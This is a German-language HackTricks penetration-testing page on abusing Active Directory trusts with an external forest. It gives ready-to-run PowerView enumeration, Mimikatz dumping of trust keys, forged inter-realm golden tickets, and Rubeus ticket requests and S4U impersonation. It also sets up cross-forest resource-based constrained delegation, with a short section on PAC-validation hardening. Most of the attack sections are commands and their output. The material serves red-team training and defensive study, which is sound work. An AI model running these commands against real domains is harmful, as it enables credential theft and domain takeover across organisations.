# <span class="translation-source-anchor" id="external-forest-domain---oneway-inbound-or-bidirectional"></span>Externe Forest-Domäne – unidirektional (eingehend) oder bidirektional

{{#include ../../banners/hacktricks-training.md}}

In diesem Szenario vertraut eine externe Domäne Ihrer Domäne (oder beide vertrauen einander), sodass Sie irgendeine Art von Zugriff darauf erhalten können.

## <span class="translation-source-anchor" id="enumeration"></span>Aufzählung

Zunächst müssen Sie die **Aufzählung** des **Vertrauens** durchführen:

```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM

# Get name of DC of the other domain
Get-DomainComputer -Domain domain.external -Properties DNSHostName
dnshostname
-----------
dc.domain.external

# Groups that contain users outside of its domain and return its members
Get-DomainForeignGroupMember -Domain domain.external
GroupDomain             : domain.external
GroupName               : Administrators
GroupDistinguishedName  : CN=Administrators,CN=Builtin,DC=domain,DC=external
MemberDomain            : domain.external
MemberName              : S-1-5-21-3263068140-2042698922-2891547269-1133
MemberDistinguishedName : CN=S-1-5-21-3263068140-2042698922-2891547269-1133,CN=ForeignSecurityPrincipals,DC=domain,
                          DC=external

# Get name of the principal in the current domain member of the cross-domain group
ConvertFrom-SID S-1-5-21-3263068140-2042698922-2891547269-1133
DEV\External Admins

# Get members of the cros-domain group
Get-DomainGroupMember -Identity "External Admins" | select MemberName
MemberName
----------
crossuser

# Lets list groups members
## Check how the "External Admins" is part of the Administrators group in that DC
Get-NetLocalGroupMember -ComputerName dc.domain.external
ComputerName : dc.domain.external
GroupName    : Administrators
MemberName   : SUB\External Admins
SID          : S-1-5-21-3263068140-2042698922-2891547269-1133
IsGroup      : True
IsDomain     : True

# You may also enumerate where foreign groups and/or users have been assigned
# local admin access via Restricted Group by enumerating the GPOs in the foreign domain.

# Additional trust hygiene checks (AD RSAT / AD module)
Get-ADTrust -Identity domain.external -Properties SelectiveAuthentication,SIDFilteringQuarantined,SIDFilteringForestAware,TGTDelegation,ForestTransitive
```

> `SelectiveAuthentication`/`SIDFiltering*` zeigen Ihnen schnell, ob Cross-Forest-Missbrauchswege (RBCD, SIDHistory) wahrscheinlich ohne zusätzliche Voraussetzungen funktionieren.<sup>[[2]](#references)</sup>

Bei der vorherigen Aufzählung wurde festgestellt, dass sich der Benutzer **`crossuser`** in der Gruppe **`External Admins`** befindet, die **Administratorzugriff** auf dem **DC der externen Domäne** hat.

## <span class="translation-source-anchor" id="initial-access"></span>Erster Zugriff

Wenn Sie keinen **besonderen** Zugriff Ihres Benutzers in der anderen Domäne finden **konnten** , können Sie trotzdem zur AD-Methodik zurückkehren und versuchen, Ihre Berechtigungen von einem **nicht privilegierten Benutzer auszuweiten** (zum Beispiel durch Kerberoasting):

Mit **Powerview-Funktionen** können Sie die **andere Domäne** mithilfe des Parameters `-Domain` **aufzählen** , wie hier:

```bash
Get-DomainUser -SPN -Domain domain_name.local | select SamAccountName
```


{{#ref}}
./
{{#endref}}

## <span class="translation-source-anchor" id="impersonation"></span>Identitätswechsel

### <span class="translation-source-anchor" id="logging-in"></span>Anmelden

Mit einer regulären Methode und den Anmeldedaten der Benutzer, die Zugriff auf die externe Domäne haben, sollten Sie auf Folgendes zugreifen können:

```bash
Enter-PSSession -ComputerName dc.external_domain.local -Credential domain\administrator
```

### <span class="translation-source-anchor" id="sid-history-abuse"></span>Missbrauch des SID-Verlaufs

Sie können auch den [**SID-Verlauf**](sid-history-injection.md) über eine Forest-Vertrauensstellung hinweg missbrauchen.

Wenn ein Benutzer **von einem Forest in einen anderen migriert** wird und **die SID-Filterung nicht aktiviert ist**, kann man **eine SID aus dem anderen Forest hinzufügen**, und diese **SID** wird bei der Authentifizierung **über die Vertrauensstellung hinweg** dem **Benutzertoken** **hinzugefügt** .

> [!WARNING]
> Zur Erinnerung: Sie können den Signaturschlüssel mit abrufen
>
> ```bash
> Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.domain.local
> ```

Sie könnten mit dem **vertrauenswürdigen** Schlüssel ein **TGT mit dem Identitätswechsel** des Benutzers der aktuellen Domäne **signieren** .

```bash
# Get a TGT for the cross-domain privileged user to the other domain
Invoke-Mimikatz -Command '"kerberos::golden /user:<username> /domain:<current domain> /SID:<current domain SID> /rc4:<trusted key> /target:<external.domain> /ticket:C:\path\save\ticket.kirbi"'

# Use this inter-realm TGT to request a TGS in the target domain to access the CIFS service of the DC
## We are asking to access CIFS of the external DC because in the enumeration we show the group was part of the local administrators group
Rubeus.exe asktgs /service:cifs/dc.domain.external /domain:dc.domain.external /dc:dc.domain.external /ticket:C:\path\save\ticket.kirbi /nowrap

# Now you have a TGS to access the CIFS service of the domain controller
```

### <span class="translation-source-anchor" id="full-way-impersonating-the-user"></span>Vollständiger Weg zum Identitätswechsel des Benutzers

```bash
# Get a TGT of the user with cross-domain permissions
Rubeus.exe asktgt /user:crossuser /domain:sub.domain.local /aes256:70a673fa756d60241bd74ca64498701dbb0ef9c5fa3a93fe4918910691647d80 /opsec /nowrap

# Get a TGT from the current domain for the target domain for the user
Rubeus.exe asktgs /service:krbtgt/domain.external /domain:sub.domain.local /dc:dc.sub.domain.local /ticket:doIFdD[...snip...]MuSU8= /nowrap

# Use this inter-realm TGT to request a TGS in the target domain to access the CIFS service of the DC
## We are asking to access CIFS of the external DC because in the enumeration we show the group was part of the local administrators group
Rubeus.exe asktgs /service:cifs/dc.domain.external /domain:dc.domain.external /dc:dc.domain.external /ticket:doIFMT[...snip...]5BTA== /nowrap

# Now you have a TGS to access the CIFS service of the domain controller
```

### <span class="translation-source-anchor" id="cross-forest-rbcd-when-you-control-a-machine-account-in-the-trusting-forest-no-sid-filtering--selective-auth"></span>Forestübergreifendes RBCD, wenn Sie ein Computerkonto im vertrauenden Forest kontrollieren (keine SID-Filterung/selektive Authentifizierung)

Wenn Ihr fremder Prinzipal (FSP) Mitglied einer Gruppe ist, die Computerobjekte im vertrauenden Forest erstellen oder ändern kann (z. B. `Account Operators` oder eine benutzerdefinierte Bereitstellungsgruppe), können Sie **ressourcenbasierte eingeschränkte Delegierung** auf einem Zielhost dieses Forests konfigurieren und sich als beliebiger Benutzer dort ausgeben:

```bash
# 1) From the trusted domain, create or compromise a machine account (MYLAB$) you control
# 2) In the trusting forest (domain.external), set msDS-AllowedToAct on the target host for that account
Set-ADComputer -Identity victim-host$ -PrincipalsAllowedToDelegateToAccount MYLAB$
# or with PowerView
Set-DomainObject victim-host$ -Set @{'msds-allowedtoactonbehalfofotheridentity'=$sidbytes_of_MYLAB}

# 3) Use the inter-forest TGT to perform S4U to victim-host$ and get a CIFS ticket as DA of the trusting forest
Rubeus.exe s4u /ticket:interrealm_tgt.kirbi /impersonate:EXTERNAL\Administrator /target:victim-host.domain.external /protocol:rpc
```

Dies funktioniert nur, wenn **SelectiveAuthentication deaktiviert ist** und die **SID-Filterung** Ihre kontrollierte SID nicht entfernt. Dies ist ein schneller lateraler Angriffspfad, der das Fälschen des SID-Verlaufs vermeidet und bei Überprüfungen von Vertrauensstellungen oft übersehen wird.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="pac-validation-hardening"></span>Härtung der PAC-Validierung

Aktualisierungen der PAC-Signaturvalidierung für **CVE-2024-26248**/**CVE-2024-29056** erzwingen die Signierung von Tickets zwischen Forests. Im **Kompatibilitätsmodus** können gefälschte Interrealm-PAC-/SIDHistory-/S4U-Pfade auf nicht gepatchten DCs weiterhin funktionieren. Im **Erzwingungsmodus** werden nicht signierte oder manipulierte PAC-Daten, die eine Forest-Vertrauensstellung passieren, zurückgewiesen, sofern Sie nicht auch über den Schlüssel der Ziel-Forest-Vertrauensstellung verfügen. Registrierungsüberschreibungen (`PacSignatureValidationLevel`, `CrossDomainFilteringLevel`) können dies abschwächen, solange sie verfügbar sind.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Microsoft KB5037754 – Änderungen an der PAC-Validierung für CVE-2024-26248 und CVE-2024-29056](https://support.microsoft.com/en-au/topic/how-to-manage-pac-validation-changes-related-to-cve-2024-26248-and-cve-2024-29056-6e661d4f-799a-4217-b948-be0a1943fef1)
- [2] [MS-PAC-Spezifikation – Details zur SID-Filterung und zur Transformation von Ansprüchen](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/55fc19f2-55ba-4251-8a6a-103dd7c66280)

{{#include ../../banners/hacktricks-training.md}}
